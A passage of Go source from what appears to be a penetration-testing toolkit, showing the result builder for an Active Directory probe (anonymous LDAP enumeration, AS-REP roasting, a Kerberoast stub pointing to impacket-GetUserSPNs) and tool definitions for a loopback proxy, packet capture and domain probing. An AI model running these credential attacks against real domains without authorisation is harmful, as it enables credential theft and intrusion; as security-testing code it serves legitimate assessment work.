			"url":      "kerberos://" + net.JoinHostPort(dcIP, "88"),
		})
	}
	return map[string]any{
		"tool":        "domain",
		"target":      targetHost,
		"domain":      domain,
		"realm":       realm,
		"dc_ip":       dcIP,
		"success":     ldapOK || asrepOK,
		"vulnerable":  len(findings) > 0,
		"ldap":        ldapRes,
		"asrep_roast": asrepRes,
		"kerberoast": map[string]any{
			"success": false, "spns": []map[string]any{},
			"note": "原生 TGS-REQ 需要 TGT 会话密钥；可结合 Kali 的 impacket-GetUserSPNs",
		},
		"findings":   findings,
		"confidence": "medium",
		"confidence_score": func() float64 {
			if len(findings) > 0 {
				return 0.8
			}
			return 0.3
		}(),
	}, nil
}

func netAuxTools() []toolDef {
	return []toolDef{
		localTool("proxy", "启动本地 HTTP 代理捕获请求（回环地址，限时自动关闭，敏感字段脱敏）", []argSpec{
			intArg("port", "监听端口（0 表示随机端口，默认 8080）", false, 0, 65535),
			optStr("proxy_host", "监听地址（必须为回环地址，默认 127.0.0.1）"),
			intArg("proxy_duration", "运行秒数（默认 15）", false, 1, 120),
		}, false, false, proxyRun),
		localTool("capture", "抓包（proxy 模式：本地 HTTP 代理；或使用本机 tcpdump/tshark 抓包）", []argSpec{
			optStr("capture_iface", "网卡名（默认 any；仅允许字母数字 _.:@-）"),
			intArg("capture_count", "最大抓包条数（默认 1000）", false, 1, 10000),
			optStr("capture_filter", "BPF 过滤表达式（最长 200，无 shell 解释）"),
			intArg("capture_timeout", "超时秒数（默认 60）", false, 2, 120),
			boolArg("capture_http", "未指定过滤时抓取 HTTP 80"),
			boolArg("capture_tls", "未指定过滤时抓取 TLS 443"),
			boolArg("realtime", "实时输出（兼容参数）"),
		}, false, false, captureRun),
		netTool("domain", "域环境原生探测（LDAP 匿名枚举 + 原生 AS-REP Roast）", []argSpec{
			strArg("target", "目标域或域控 IP/主机名", true),
			optStr("dc_ip", "域控 IP（默认使用 target）"),
			optStr("domain", "AD 域名（默认从 target 推断）"),
			optStr("username", "用户名（LDAP 绑定/AS-REP 目标）"),
			optStr("password", "密码（LDAP 绑定）"),
			optStr("userlist", "用户名列表文件（受 AIMY_TOOLS_FILE_ROOT 限制）"),
			boolArg("native", "使用原生实现（兼容参数）"),
			intArg("timeout", "单步超时秒数（默认 10，上限 30）", false, 1, 30),
		}, domainRun),
	}
}
